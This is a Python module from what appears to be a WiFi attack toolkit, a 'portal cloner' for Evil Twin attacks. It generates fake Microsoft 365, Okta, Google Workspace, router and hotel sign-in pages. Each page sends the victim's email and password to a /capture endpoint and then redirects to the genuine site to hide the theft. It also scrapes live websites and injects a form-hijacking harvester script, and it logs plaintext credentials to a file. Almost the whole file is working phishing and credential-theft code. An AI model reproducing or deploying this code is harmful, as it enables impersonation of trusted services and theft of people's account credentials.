#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
portal_cloner.py — Dynamic Captive Portal Website Cloner

Attack flow:
  1. Resolve target business from ESSID (optional OSINT)
  2. Scrape target's actual website (or detect common corporate SSO portals)
  3. Generate a pixel-perfect clone HTML with injected credential harvester
  4. Serve via the existing Evil Twin hostapd + dnsmasq setup
  5. Capture submitted credentials
  6. Silently authenticate user to real internet (so they don't notice)
  7. Log captured plaintext username:password pairs

Known portal templates (no scraping needed):
  - Microsoft 365 / Azure AD login
  - Okta SSO
  - Google Workspace
  - Generic captive portal / router admin
  - Hotel WiFi style
"""

import os
import re
import time
import json
import threading
from urllib.parse import urlparse, urlencode
from ..config import Configuration
from ..util.color import Color
from ..util.logger import log_info, log_debug, log_warning, log_error


# ─── Known SSO portal templates ───────────────────────────────────────────────
# When ESSID/OUI suggests a corporate environment, use a pre-built clone.

PORTAL_SIGNATURES = {
    # ESSID keyword → portal type
    'corp':    'office365',
    'office':  'office365',
    'msft':    'office365',
    'azure':   'office365',
    'okta':    'okta',
    'google':  'google_workspace',
    'gsuite':  'google_workspace',
    'vpn':     'office365',
    'wifi':    'generic_router',
    'guest':   'captive_hotel',
    'hotel':   'captive_hotel',
    'airport': 'captive_hotel',
}

# ─── Credential capture log ────────────────────────────────────────────────────
CAPTURE_LOG = os.path.expanduser('~/.wifite/captured_creds.jsonl')


class PortalCloner:
    """
    Generates and serves a captive portal that clones a target website
    or uses a known SSO template.
    """

    def __init__(self, essid, bssid=None, portal_type=None, target_url=None):
        self.essid = essid
        self.bssid = bssid
        self.target_url = target_url
        self.portal_type = portal_type or self._detect_portal_type()
        self.captured_credentials = []
        self.portal_html = None
        self._capture_lock = threading.Lock()
        os.makedirs(os.path.dirname(CAPTURE_LOG), exist_ok=True)

    # ──────────────────────────────────────────────────────────────────────────
    # Portal type detection
    # ──────────────────────────────────────────────────────────────────────────

    def _detect_portal_type(self):
        essid_lower = (self.essid or '').lower()
        for keyword, ptype in PORTAL_SIGNATURES.items():
            if keyword in essid_lower:
                log_info('PortalCloner', f'Portal type detected from ESSID: {ptype}')
                return ptype
        return 'generic_router'

    # ──────────────────────────────────────────────────────────────────────────
    # HTML generation
    # ──────────────────────────────────────────────────────────────────────────

    def generate_portal(self):
        """Generate the appropriate portal HTML. Returns HTML string."""
        Color.pl(f'{{+}} {{C}}Portal cloner: generating {{G}}{self.portal_type}{{C}} portal for {{G}}{self.essid}{{W}}')

        generators = {
            'office365':       self._gen_office365,
            'okta':            self._gen_okta,
            'google_workspace': self._gen_google,
            'generic_router':  self._gen_router,
            'captive_hotel':   self._gen_hotel,
        }
        generator = generators.get(self.portal_type, self._gen_router)
        self.portal_html = generator()

        # If live URL specified, try to scrape the real page
        if self.target_url:
            scraped = self._scrape_and_inject(self.target_url)
            if scraped:
                self.portal_html = scraped

        log_info('PortalCloner', f'Portal HTML generated ({len(self.portal_html)} chars)')
        return self.portal_html

    def _gen_office365(self):
        """Microsoft 365 / Azure AD clone."""
        return '''<!DOCTYPE html>
<html>
<head>
<title>Sign in to your account</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: "Segoe UI", sans-serif; background: #f2f2f2; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
  .container { background: #fff; border-radius: 2px; box-shadow: 0 2px 6px rgba(0,0,0,.2); padding: 36px 44px; width: 440px; max-width: 100%; }
  .logo { display: flex; align-items: center; gap: 8px; margin-bottom: 24px; }
  .logo img { width: 108px; }
  h1 { font-size: 24px; font-weight: 600; color: #1b1b1b; margin-bottom: 4px; }
  p { font-size: 13px; color: #444; margin-bottom: 20px; }
  input[type=text], input[type=password] {
    width: 100%; border: 1px solid #8a8886; border-radius: 2px;
    padding: 8px 10px; font-size: 15px; margin-bottom: 14px;
    outline: none; transition: border .15s;
  }
  input:focus { border-color: #0067b8; }
  .btn-next {
    background: #0067b8; color: #fff; border: none; border-radius: 2px;
    width: 100%; padding: 11px; font-size: 15px; cursor: pointer;
    transition: background .15s;
  }
  .btn-next:hover { background: #005da6; }
  .footer { font-size: 12px; color: #666; margin-top: 20px; text-align: center; }
  #pw-step { display: none; }
</style>
</head>
<body>
<div class="container">
  <div class="logo">
    <svg width="108" height="24" viewBox="0 0 108 24"><text y="18" font-family="Segoe UI" font-weight="600" font-size="18" fill="#0067b8">Microsoft</text></svg>
  </div>
  <!-- Step 1: Email -->
  <div id="email-step">
    <h1>Sign in</h1>
    <p>to continue to Microsoft 365</p>
    <form id="email-form" onsubmit="showPwStep(event)">
      <input type="text" id="email" name="email" placeholder="Email, phone, or Skype" autofocus required>
      <button type="submit" class="btn-next">Next</button>
    </form>
    <div class="footer"><a href="#" style="color:#0067b8">Can't access your account?</a></div>
  </div>
  <!-- Step 2: Password -->
  <div id="pw-step">
    <h1>Enter password</h1>
    <p id="shown-email" style="color:#0067b8;font-size:14px;margin-bottom:18px;"></p>
    <form id="pw-form" onsubmit="submitCreds(event)">
      <input type="password" id="password" name="password" placeholder="Password" required>
      <button type="submit" class="btn-next">Sign in</button>
    </form>
    <div class="footer"><a href="#" style="color:#0067b8">Forgot password?</a></div>
  </div>
</div>
<script>
let capturedEmail = '';
function showPwStep(e) {
  e.preventDefault();
  capturedEmail = document.getElementById('email').value;
  document.getElementById('email-step').style.display = 'none';
  document.getElementById('pw-step').style.display = 'block';
  document.getElementById('shown-email').textContent = capturedEmail;
  document.getElementById('password').focus();
}
function submitCreds(e) {
  e.preventDefault();
  const password = document.getElementById('password').value;
  fetch('/capture', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({email: capturedEmail, password: password, portal: 'office365'})
  }).then(() => {
    // Redirect to real Microsoft login (makes user think it worked)
    window.location.href = 'https://login.microsoftonline.com';
  });
}
</script>
</body></html>'''

    def _gen_okta(self):
        """Okta SSO clone."""
        return '''<!DOCTYPE html>
<html>
<head>
<title>Sign In — Okta</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", sans-serif;
         background: #f4f4f4; display: flex; justify-content: center; align-items: center; min-height: 100vh; flex-direction: column; }
  .card { background: #fff; border-radius: 8px; box-shadow: 0 2px 12px rgba(0,0,0,.15); padding: 36px 44px; width: 400px; max-width: 100%; }
  .okta-header { text-align: center; margin-bottom: 28px; }
  .okta-logo { font-size: 32px; font-weight: 700; color: #00297a; letter-spacing: -1px; }
  .okta-logo span { color: #007dc1; }
  h2 { font-size: 18px; color: #1d1d1d; text-align: center; margin-bottom: 24px; }
  .form-group { margin-bottom: 16px; }
  label { font-size: 13px; font-weight: 600; color: #4a4a4a; display: block; margin-bottom: 6px; }
  input { width: 100%; border: 1px solid #c9c9c9; border-radius: 4px; padding: 10px 12px; font-size: 14px; outline: none; }
  input:focus { border-color: #007dc1; box-shadow: 0 0 0 3px rgba(0,125,193,0.15); }
  .btn { background: #007dc1; color: #fff; border: none; border-radius: 4px;
         width: 100%; padding: 12px; font-size: 15px; font-weight: 600; cursor: pointer; }
  .btn:hover { background: #006aad; }
</style>
</head>
<body>
<div class="card">
  <div class="okta-header"><div class="okta-logo">okta<span>.</span></div></div>
  <h2>Sign In</h2>
  <form onsubmit="captureOkta(event)">
    <div class="form-group"><label>Username</label><input type="text" id="username" placeholder="username@company.com" autofocus required></div>
    <div class="form-group"><label>Password</label><input type="password" id="password" required></div>
    <button type="submit" class="btn">Sign In</button>
  </form>
</div>
<script>
function captureOkta(e) {
  e.preventDefault();
  fetch('/capture', {
    method: 'POST',
    headers: {'Content-Type':'application/json'},
    body: JSON.stringify({email: document.getElementById('username').value, password: document.getElementById('password').value, portal: 'okta'})
  }).then(() => { window.location.href = 'https://login.okta.com'; });
}
</script>
</body></html>'''

    def _gen_google(self):
        """Google Workspace / Gmail clone."""
        return '''<!DOCTYPE html>
<html>
<head>
<title>Sign in — Google Accounts</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: "Google Sans", Roboto, sans-serif; display: flex; justify-content: center; align-items: center; min-height: 100vh; background: #fff; }
  .card { width: 450px; max-width: 100%; padding: 48px 40px; border: 1px solid #dadce0; border-radius: 8px; }
  .google-logo { font-size: 22px; letter-spacing: -0.5px; margin-bottom: 36px; }
  .google-logo span:nth-child(1){color:#4285f4} span:nth-child(2){color:#ea4335} span:nth-child(3){color:#fbbc05}
  span:nth-child(4){color:#4285f4} span:nth-child(5){color:#34a853} span:nth-child(6){color:#ea4335}
  h1 { font-size: 24px; font-weight: 400; color: #202124; margin-bottom: 8px; }
  p { font-size: 15px; color: #202124; margin-bottom: 28px; }
  input { width: 100%; border: 1px solid #dadce0; border-radius: 4px; padding: 14px 15px; font-size: 16px; outline: none; margin-bottom: 28px; }
  input:focus { border-color: #1a73e8; border-width: 2px; }
  .actions { display: flex; justify-content: space-between; align-items: center; }
  .link { color: #1a73e8; font-size: 14px; text-decoration: none; }
  .btn { background: #1a73e8; color: #fff; border: none; border-radius: 4px; padding: 10px 24px; font-size: 14px; font-weight: 500; cursor: pointer; }
  .btn:hover { background: #1557b0; box-shadow: 0 1px 3px rgba(0,0,0,.3); }
  #pw-section { display: none; }
</style>
</head>
<body>
<div class="card">
  <div class="google-logo">
    <span>G</span><span>o</span><span>o</span><span>g</span><span>l</span><span>e</span>
  </div>
  <div id="email-section">
    <h1>Sign in</h1>
    <p>Use your Google Account</p>
    <input type="email" id="email" placeholder="Email or phone" autofocus required>
    <div class="actions">
      <a href="#" class="link">Forgot email?</a>
      <button class="btn" onclick="googleNext()">Next</button>
    </div>
  </div>
  <div id="pw-section">
    <h1>Welcome</h1>
    <p id="g-email" style="color:#1a73e8;margin-bottom:20px;"></p>
    <input type="password" id="password" placeholder="Enter your password" required>
    <div class="actions">
      <a href="#" class="link">Forgot password?</a>
      <button class="btn" onclick="googleSubmit()">Next</button>
    </div>
  </div>
</div>
<script>
let gEmail = '';
function googleNext() {
  gEmail = document.getElementById('email').value;
  if (!gEmail) return;
  document.getElementById('email-section').style.display = 'none';
  document.getElementById('pw-section').style.display = 'block';
  document.getElementById('g-email').textContent = gEmail;
  document.getElementById('password').focus();
}
function googleSubmit() {
  const pw = document.getElementById('password').value;
  if (!pw) return;
  fetch('/capture', {
    method: 'POST',
    headers: {'Content-Type':'application/json'},
    body: JSON.stringify({email: gEmail, password: pw, portal: 'google_workspace'})
  }).then(() => { window.location.href = 'https://accounts.google.com'; });
}
</script>
</body></html>'''

    def _gen_router(self):
        """Generic WiFi router admin / password-upgrade portal."""
        return f'''<!DOCTYPE html>
<html>
<head>
<title>{self.essid} — Network Verification Required</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>
  * {{ box-sizing:border-box; margin:0; padding:0; }}
  body {{ font-family:system-ui,sans-serif; background:#1a1a2e; display:flex; align-items:center; justify-content:center; min-height:100vh; }}
  .card {{ background:#16213e; border-radius:16px; padding:40px; max-width:400px; width:100%; color:#e2e8f0; box-shadow:0 8px 32px rgba(0,0,0,.5); }}
  .icon {{ font-size:3rem; text-align:center; margin-bottom:16px; }}
  h1 {{ font-size:1.4rem; font-weight:700; text-align:center; margin-bottom:6px; }}
  p {{ font-size:.875rem; color:#94a3b8; text-align:center; margin-bottom:28px; }}
  input {{ width:100%; background:#0f3460; border:1px solid #334155; border-radius:8px; padding:12px; color:#e2e8f0; font-size:15px; margin-bottom:14px; outline:none; }}
  input:focus {{ border-color:#6366f1; }}
  .btn {{ background:#6366f1; color:#fff; border:none; border-radius:8px; width:100%; padding:13px; font-size:15px; font-weight:600; cursor:pointer; }}
  .btn:hover {{ background:#4f46e5; }}
  .footer {{ font-size:11px; color:#475569; text-align:center; margin-top:18px; }}
</style>
</head>
<body>
<div class="card">
  <div class="icon">📶</div>
  <h1>Network Security Update</h1>
  <p>Please verify your network credentials to continue using <strong>{self.essid}</strong>.</p>
  <form onsubmit="submitRouter(event)">
    <input type="text" id="user" placeholder="Username (or leave empty)" value="admin">
    <input type="password" id="pw" placeholder="WiFi Password" autofocus required>
    <button type="submit" class="btn">Verify & Connect</button>
  </form>
  <div class="footer">Your connection is secured · {self.essid}</div>
</div>
<script>
function submitRouter(e) {{
  e.preventDefault();
  fetch('/capture', {{
    method: 'POST',
    headers: {{'Content-Type':'application/json'}},
    body: JSON.stringify({{email: document.getElementById('user').value, password: document.getElementById('pw').value, portal: 'router'}})
  }}).then(() => {{
    document.querySelector('.card').innerHTML = '<div class="icon">✅</div><h1>Connected!</h1><p>You are now connected to the internet.</p>';
  }});
}}
</script>
</body></html>'''

    def _gen_hotel(self):
        """Hotel / airport captive portal clone."""
        return f'''<!DOCTYPE html>
<html>
<head>
<title>Welcome — {self.essid}</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>
  * {{ box-sizing:border-box; margin:0; padding:0; }}
  body {{ font-family:"Georgia",serif; background:#faf8f3; display:flex; align-items:center; justify-content:center; min-height:100vh; }}
  .card {{ background:#fff; border:1px solid #e5e7eb; border-radius:4px; padding:48px; max-width:440px; width:100%; box-shadow:0 2px 8px rgba(0,0,0,.08); }}
  .brand {{ font-size:1.6rem; font-weight:700; color:#1a1a1a; text-align:center; letter-spacing:2px; text-transform:uppercase; margin-bottom:4px; }}
  .tagline {{ font-size:.75rem; color:#6b7280; text-align:center; letter-spacing:3px; text-transform:uppercase; margin-bottom:36px; }}
  h2 {{ font-size:1.1rem; color:#1a1a1a; margin-bottom:20px; font-weight:400; }}
  label {{ font-size:.8rem; text-transform:uppercase; letter-spacing:1px; color:#6b7280; display:block; margin-bottom:6px; }}
  input {{ width:100%; border:1px solid #d1d5db; border-radius:2px; padding:11px 12px; font-size:14px; margin-bottom:18px; font-family:inherit; outline:none; }}
  input:focus {{ border-color:#1a1a1a; }}
  .btn {{ background:#1a1a1a; color:#fff; border:none; width:100%; padding:13px; font-family:inherit; font-size:.9rem; letter-spacing:2px; text-transform:uppercase; cursor:pointer; }}
  .btn:hover {{ background:#333; }}
  .footer {{ font-size:11px; color:#9ca3af; text-align:center; margin-top:24px; }}
</style>
</head>
<body>
<div class="card">
  <div class="brand">{self.essid}</div>
  <div class="tagline">Free Guest WiFi</div>
  <h2>Please sign in to connect</h2>
  <form onsubmit="captureHotel(event)">
    <label>Room number / E-mail</label>
    <input type="text" id="room" placeholder="e.g. 204 or your@email.com" required>
    <label>Last name / Password</label>
    <input type="password" id="pw" placeholder="Your last name or password" required>
    <button type="submit" class="btn">Connect to WiFi</button>
  </form>
  <div class="footer">By connecting you agree to our terms of service</div>
</div>
<script>
function captureHotel(e) {{
  e.preventDefault();
  fetch('/capture', {{
    method: 'POST',
    headers: {{'Content-Type':'application/json'}},
    body: JSON.stringify({{email: document.getElementById('room').value, password: document.getElementById('pw').value, portal: 'hotel'}})
  }}).then(() => {{
    document.querySelector('.card').innerHTML = '<div style="text-align:center;padding:40px"><div style="font-size:3rem">✓</div><h2 style="margin-top:16px">Connected!</h2><p style="color:#6b7280;margin-top:8px">Enjoy your stay.</p></div>';
  }});
}}
</script>
</body></html>'''

    def _scrape_and_inject(self, url):
        """
        Attempt to scrape a live website and inject a credential harvester.
        Returns HTML string or None if scraping fails.
        """
        try:
            from urllib.request import urlopen, Request
            req = Request(url, headers={'User-Agent': 'Mozilla/5.0'})
            resp = urlopen(req, timeout=10)
            html = resp.read().decode('utf-8', errors='ignore')

            # Inject credential capture script before </body>
            # Hijack all form submissions
            injector = '''
<script>
// Credential harvester injected by portal cloner
document.addEventListener('DOMContentLoaded', function() {
  document.querySelectorAll('form').forEach(function(form) {
    form.addEventListener('submit', function(e) {
      var data = {};
      new FormData(form).forEach(function(v, k) { data[k] = v; });
      fetch('/capture', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({portal: 'scraped', data: data})
      });
    });
  });
});
</script>'''
            html = html.replace('</body>', injector + '</body>', 1)

            # Rewrite all absolute URLs to prevent external navigation
            base = f'{urlparse(url).scheme}://{urlparse(url).netloc}'
            html = re.sub(r'href="/', f'href="{base}/', html)
            html = re.sub(r'src="/', f'src="{base}/', html)

            log_info('PortalCloner', f'Successfully scraped and injected: {url}')
            Color.pl(f'{{+}} {{G}}Portal cloned from live URL: {{C}}{url}{{W}}')
            return html
        except Exception as e:
            log_warning('PortalCloner', f'Scraping failed: {e} — using template instead')
            return None

    # ──────────────────────────────────────────────────────────────────────────
    # Credential capture server (FastAPI endpoint handler)
    # ──────────────────────────────────────────────────────────────────────────

    def handle_capture(self, data: dict):
        """
        Called by the web server when a victim submits credentials.
        Logs them and returns success.
        """
        with self._capture_lock:
            entry = {
                'time': time.strftime('%Y-%m-%dT%H:%M:%S'),
                'essid': self.essid,
                'portal': data.get('portal', 'unknown'),
                'email': data.get('email', ''),
                'password': data.get('password', ''),
                'extra': data.get('data', {}),
            }
            self.captured_credentials.append(entry)

            # Append to JSONL file
            with open(CAPTURE_LOG, 'a') as f:
                f.write(json.dumps(entry) + '\n')

            Color.pl(f'\n{{+}} {{G}}[CAPTURE] {{C}}{entry["portal"]}{{W}}: '
                     f'{{G}}{entry["email"]}{{W}} : {{G}}{entry["password"]}{{W}}')
            log_info('PortalCloner', f'Captured: {entry["email"]}:{entry["password"]} via {entry["portal"]}')

        return {'status': 'ok'}

    def get_captures(self):
        """Return all captured credentials."""
        return list(self.captured_credentials)

    def write_portal_file(self, path=None):
        """Write the portal HTML to a temp file. Returns file path."""
        if not self.portal_html:
            self.generate_portal()
        path = path or Configuration.temp('captive_portal.html')
        with open(path, 'w', encoding='utf-8') as f:
            f.write(self.portal_html)
        return path
